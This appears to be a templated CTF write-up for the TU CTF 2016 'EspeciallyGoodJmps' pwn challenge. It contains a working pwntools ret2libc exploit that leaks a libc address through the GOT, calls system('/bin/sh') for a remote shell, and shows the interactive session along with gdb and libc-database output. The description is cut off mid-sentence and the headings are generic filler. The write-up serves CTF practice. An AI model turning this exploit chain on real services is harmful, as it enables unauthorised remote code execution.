# EspeciallyGoodJmps (pwn-75)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0FCE158A628598FA`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2016/pwn/especiallygoodjmps/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2016/pwn/especiallygoodjmps/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tu CTF 2016
**Difficulty:** 

## Description

Pop a shell. Binary is hosted at: {target_ip}:7575 EDIT: ASLR is enabled on remote server. But ASLR is enabled, so locating shellcode on the stack might be a pain. There are many approches to pwn it, mine was rather complicated than other exploits I saw after the CTF. So, first leak an address from libc by reading GOT entry for puts() i.e. call puts(GOT[puts]).Once I have a libc's leaked address I'll find the version using libc-database. libc-database can find versions of libc just by the LSB of the leak. We find by the leak that its LSB is 0xc10. So we have 2 candidates and both have same offsets. Now we can easily calculate the offsets for system() and "/bin/sh" in libc once we have lea

## Concept

Reproduce the documented solution for EspeciallyGoodJmps (pwn-75) and recover the flag.

## Objective

Reproduce the documented solution for EspeciallyGoodJmps (pwn-75) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/5 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file 23e4f31a5a8801a554e1066e26eb34745786f4c4
23e4f31a5a8801a554e1066e26eb34745786f4c4: ELF 32-bit LSB  executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=afcb1c16b8d5a795af98824aaede8fabc045d4ed, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
checksec --file 23e4f31a5a8801a554e1066e26eb34745786f4c4
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   23e4f31a5a8801a554e1066e26eb34745786f4c4
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
gdb-peda$ r
Starting program: /tmp/23e4f31a5a8801a554e1066e26eb34745786f4c4
What's your name?
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
What's your favorite number?
1
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA, 1 is an odd number!

Program received signal SIGSEGV, Segmentation fault.
[----------------------------------registers-----------------------------------]
EAX: 0x0
EBX: 0xf7fa6000 --> 0x1a8da8
ECX: 0xf7fa7878 --> 0x0
EDX: 0x0
ESI: 0x0
EDI: 0x0
EBP: 0x41414141 ('AAAA')
ESP: 0xffffd490 ('A' )
EIP: 0x41414141 ('AAAA')
EFLAGS: 0x10282 (carry parity adjust zero SIGN trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
Invalid $PC address: 0x41414141
[------------------------------------stack-------------------------------------]
0000| 0xffffd490 ('A' )
0004| 0xffffd494 ('A' )
0008| 0xffffd498 ('A' )
0012| 0xffffd49c ('A' )
0016| 0xffffd4a0 ('A' )
0020| 0xffffd4a4 ('A' )
0024| 0xffffd4a8 ('A' )
0028| 0xffffd4ac ('A' )
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value
Stopped reason: SIGSEGV
0x41414141 in ?? ()
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
./find puts c10
ubuntu-trusty-amd64-libc6-i386 (id libc6-i386_2.19-0ubuntu6.6_amd64)
ubuntu-trusty-amd64-libc6-i386 (id libc6-i386_2.19-0ubuntu6.7_amd64)
./dump libc6-i386_2.19-0ubuntu6.7_amd64
offset___libc_start_main_ret = 0x19a63
offset_system = 0x0003fcd0
offset_dup2 = 0x000d9dd0
offset_read = 0x000d9490
offset_write = 0x000d9510
offset_str_bin_sh = 0x15da84
./dump libc6-i386_2.19-0ubuntu6.6_amd64
offset___libc_start_main_ret = 0x19a63
offset_system = 0x0003fcd0
offset_dup2 = 0x000d9dd0
offset_read = 0x000d9490
offset_write = 0x000d9510
offset_str_bin_sh = 0x15da84
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from pwn import *

offset___libc_start_main_ret = 0x19a63
offset_system = 0x0003fcd0
offset_dup2 = 0x000d9dd0
offset_read = 0x000d9490
offset_write = 0x000d9510
offset_str_bin_sh = 0x15da84
offset_puts = 0x64c10

got_puts = 0x804a018
'''$ readelf -r ./23e4f31a5a8801a554e1066e26eb34745786f4c4 | grep puts
0804a018  00000407 R_386_JUMP_SLOT   00000000   puts'''

addr_main = 0x804851d

pop_ret = 0x0804839d

pad = 'A'*44

payload = pad + p32(0x080483e6) + p32(pop_ret) + p32(got_puts) + p32(addr_main) + p32(addr_main)
s = remote('{target_ip}',7575)

s.recvline()
s.sendline(payload)

s.recvline()
s.send("1\n")
s.recvline()

t=s.recv(4)
puts_leak=u32(t)
s.recvline()

payload1 = pad + p32(puts_leak - offset_puts + offset_system) + p32(pop_ret) + p32(puts_leak - offset_puts + offset_str_bin_sh)

s.sendline(payload1)
s.interactive()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** [+] Opening connection to {target_ip} on port 7575: Done

[*] Switching to interactive mode
$ ls
easy
flag.txt
$ cat flag.txt

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2016/pwn/especiallygoodjmps/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2016/pwn/especiallygoodjmps/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
